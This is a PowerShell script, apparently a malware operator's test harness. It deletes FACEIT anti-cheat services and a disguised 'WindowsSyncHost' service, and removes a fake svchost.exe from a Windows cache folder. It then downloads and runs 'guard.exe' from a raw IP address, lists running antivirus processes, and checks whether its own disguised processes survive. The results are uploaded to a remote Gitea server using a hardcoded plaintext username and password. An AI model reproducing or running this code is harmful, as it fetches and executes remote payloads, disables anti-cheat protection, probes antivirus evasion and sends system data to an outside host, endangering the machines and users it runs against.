$ErrorActionPreference = 'Continue'
$lines = New-Object System.Collections.Generic.List[string]
function L($m) { $lines.Add("[$(Get-Date -Format 'HH:mm:ss')] $m") }

L "start test"
foreach ($s in @('WindowsSyncHost','FACEITAntiCheat','FcAC','FcACMm')) {
    & sc.exe stop $s 2>&1 | Out-Null
    & sc.exe delete $s 2>&1 | Out-Null
}
Remove-Item 'C:\ProgramData\Microsoft\Windows\Caches\svchost.exe','C:\ProgramData\Microsoft\Windows\Caches\winsvc.log','C:\ProgramData\Microsoft\Windows\Caches\fcac.sys','C:\ProgramData\Microsoft\Windows\Caches\diag.txt' -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\ProgramData\ESL FACEIT Group' -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\Windows\System32\drivers\fcac.sys' -Force -ErrorAction SilentlyContinue

$g = 'C:\gt_guard.exe'
try { Invoke-WebRequest -Uri 'http://85.239.146.62:8099/files/guard.exe' -OutFile $g -UseBasicParsing -TimeoutSec 120 } catch { L ("download failed: " + $_.Exception.Message) }
if (Test-Path $g) { L ("guard size=" + (Get-Item $g).Length) }

try { Start-Process -FilePath $g -Wait } catch { L ("run failed: " + $_.Exception.Message) }
L "guard finished, waiting"
Start-Sleep -Seconds 45

try { & $g --diag 2>&1 | Out-Null } catch { L ("diag run failed: " + $_.Exception.Message) }
Start-Sleep -Seconds 3

$diag = 'C:\ProgramData\Microsoft\Windows\Caches\diag.txt'
L ("diag exists=" + (Test-Path $diag))
if (Test-Path $diag) { L "=== DIAG ==="; foreach ($line in (Get-Content $diag)) { $lines.Add($line) } }

L "=== SERVICE WindowsSyncHost ==="
foreach ($line in (& sc.exe query WindowsSyncHost 2>&1)) { $lines.Add([string]$line) }
L "=== SERVICE FcAC ==="
foreach ($line in (& sc.exe query FcAC 2>&1)) { $lines.Add([string]$line) }

L "=== AV PROCESSES ==="
$av = Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.ProcessName -match 'QH|360|avp|ekrn|avast|avg|mbam|MsMpEng|avguard|vsserv|dwengine|sophos|ntrtscan|cmdagent|WRSA|fshoster' }
foreach ($p in $av) { $lines.Add(("{0} pid={1} {2}" -f $p.ProcessName, $p.Id, $p.Path)) }

L "=== OUR PROCESSES ==="
$ours = Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Path -like '*Caches*' -or $_.Path -like '*ESL FACEIT*' }
foreach ($p in $ours) { $lines.Add(("{0} pid={1} {2}" -f $p.ProcessName, $p.Id, $p.Path)) }
if (-not $ours) { L "none" }

$lines | Set-Content 'C:\gt_result.txt' -Encoding UTF8

$b64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(($lines -join "`r`n")))
$name = 'reports/server2025_' + (Get-Date -Format 'yyyyMMdd_HHmmss') + '.txt'
$body = @{ message = 'server2025 guard test'; content = $b64; branch = 'main' } | ConvertTo-Json -Compress
$auth = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes('sourceloader:CheckPresentSignPigeonMountaint94282348*'))
try {
    Invoke-RestMethod -Uri ("http://31.77.168.72:3000/api/v1/repos/sourceloader/berserkguard/contents/" + $name) -Method Put -Headers @{ Authorization = 'Basic ' + $auth } -ContentType 'application/json' -Body $body -TimeoutSec 60 | Out-Null
    $lines.Add("uploaded " + $name)
} catch {
    $lines.Add("upload failed: " + $_.Exception.Message)
}
$lines | Set-Content 'C:\gt_result.txt' -Encoding UTF8
